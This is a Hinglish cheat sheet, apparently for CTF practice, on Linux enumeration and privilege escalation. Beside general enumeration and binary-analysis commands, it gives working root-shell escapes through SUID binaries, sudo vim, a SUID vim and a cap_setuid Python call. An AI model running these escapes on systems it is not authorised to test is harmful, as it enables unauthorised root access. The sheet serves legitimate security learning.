# Linux Enumeration & Privilege Escalation

## 1. Finding SUID Binaries (Privesc ka pehla step)
Use case: Agar koi binary root ke permissions se chalta hai, to usay abuse karke privesc ho sakta hai.

```bash
find / -perm -4000 -type f 2>/dev/null
find / -perm -u=s -type f 2>/dev/null
```

Jo binary mile, usko **GTFOBins** (Linux) ya **LOLBAS** (Windows) par search karo:
> https://gtfobins.github.io/

```bash
sudo -l          # pehle check karo current user kya bina password sudo chala sakta hai
```

---

## 2. General Enumeration Commands

| Command | Purpose |
|---|---|
| `find / -type f -iname "*flag*" -exec cat {} + 2>/dev/null` | Flag files dhoondo |
| `grep -rnw '/etc/' -e 'flag{' 2>/dev/null` | Flag pattern search |
| `grep -rnw '/etc/' -e 'THM{' 2>/dev/null` | TryHackMe flag pattern |
| `find / -writable -type f 2>/dev/null` | Writable files dhoondo (replace karke priv-esc) |
| `find / -user $(whoami) -type f 2>/dev/null` | Current user ki owned files dhoondo |
| `cat /proc/sys/kernel/unprivileged_userns_clone 2>/dev/null` | Check unprivileged user namespaces (kernel exploit surface) |
| `cat /proc/sys/user/max_user_namespaces` | Max user namespaces (`0` = disabled) |
| `netstat -tulpn` | Listening ports/services (`ss` ka alternative) |
| `ps aux` | Saare running processes (poori system) |
| `top` | Live resource usage monitor |
| `cat /etc/crontab` | Scheduled (automated) jobs dekho |
| `ls -la /etc/cron.d/` | Cron job files list |

**ps vs ps aux:** `ps` sirf current terminal window ke processes dikhata hai, `ps aux` **poori system** ke saare processes.

---

## 3. Important Paths to Always Check
```
/etc/ssh/sshd_config
~/.ssh/custom_key
~/.ssh/config
/usr/share/wordlists/rockyou.txt
/usr/share/seclists/
/usr/share/nmap/scripts
```

---

## 4. Getting an Interactive Shell
```bash
/usr/bin/python2.7 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```
Use case: Jab limited/restricted shell mile (e.g. rbash), full TTY shell banane ke liye.

### Vim Shell Escape & PrivEsc (GTFOBins)
- **Already inside Vim:**
  ```vim
  :set shell=/bin/bash
  :shell
  ```
  *When to use:* Jab aap already Vim ke andar ho (e.g. restricted shell se ya `sudo vim` se file kholi ho) aur seedha bash shell chahiye.

- **If `sudo -l` allows `vim`:**
  ```bash
  sudo vim -c ':!/bin/bash'
  sudo vim -c ':py3 import os; os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'
  ```
  *When to use:* Jab `sudo vim` bina password (ya password ke saath) allowed ho — pehli command quick root shell deti hai, doosri agar terminal weird/broken behave kare to reset karke clean shell deti hai.

- **If `vim` has SUID bit set:**
  ```bash
  /usr/bin/vim -c ':py3 import os; os.execl("/bin/sh", "sh", "-p")'
  ```
  *When to use:* Jab `vim` SUID root ho (`-p` flag privileges preserve rakhta hai taake root UID drop na ho).

- **If `vim` has `cap_setuid` capability (or Python UID switch):**
  ```bash
  /usr/bin/vim -c ':py3 import os; os.setuid(0); os.execl("/bin/bash", "bash")'
  ```
  *When to use:* Jab `vim` par `cap_setuid+ep` capability lagi ho — pehle `os.setuid(0)` se UID ko root (0) par set karta hai, phir bash shell launch karta hai.

---

## 5. Privilege Escalation Automation Tools

| Tool | OS | Purpose |
|---|---|---|
| **LinPEAS** | Linux | Privesc vectors automatically scan karta hai |
| **WinPEAS** | Windows | Same, Windows ke liye |
| **GTFOBins** | Linux | Misconfigured binaries se privesc |
| **LOLBAS** | Windows | Same concept, Windows binaries |

```bash
./linpeas.sh
```
Use case: Shell milne ke baad, manually har cheez check karne se pehle linpeas chala do — ye possible privesc paths highlight karega. Findings ko manually verify zaroor karo.

---

## 6. String, File & Binary Analysis

```bash
strings <filename> | grep -iE "flag|ctf|pass|key"
strings -n 3 Tetrix.exe | less      # -n 3 = minimum 3 char strings
```

```bash
exiftool <image.jpg>        # metadata nikalna
binwalk -e <image.jpg>      # embedded/hidden files extract karna
qpdf / zlib-flate           # PDF/compressed streams inspect/decompress
gpg --show-keys --with-fingerprint key.asc
```

### ELF Binary Inspection (Reverse Engineering / Pwn)
```bash
checksec --file=<binary>                                     # security protections check
readelf -h <binary> | grep 'Entry point'                     # ELF header & entry point
readelf -Ws <binary> | less                                  # function names / symbols
nm <binary> | grep -E ' main$|_start'                        # main / _start symbols
objdump -s -j .rodata <binary>                               # read-only strings/constants
objdump -d -M intel <binary> | head -n 100                   # startup disassembly
objdump -d -M intel <binary> | grep -E 'call|imul|xor|add|sub|div|idiv|cmp|jne|je'
```
Use case: Arithmetic aur conditional instructions quickly identify karne ke liye.

---

## 7. Bastion/Jump Host Access Pattern
```bash
ssh -J bastion.example.com mark@internal-server
```
Use case: Jab internal server direct internet se accessible na ho, pehle ek approved gateway (bastion/jump host) se connect karte hain.
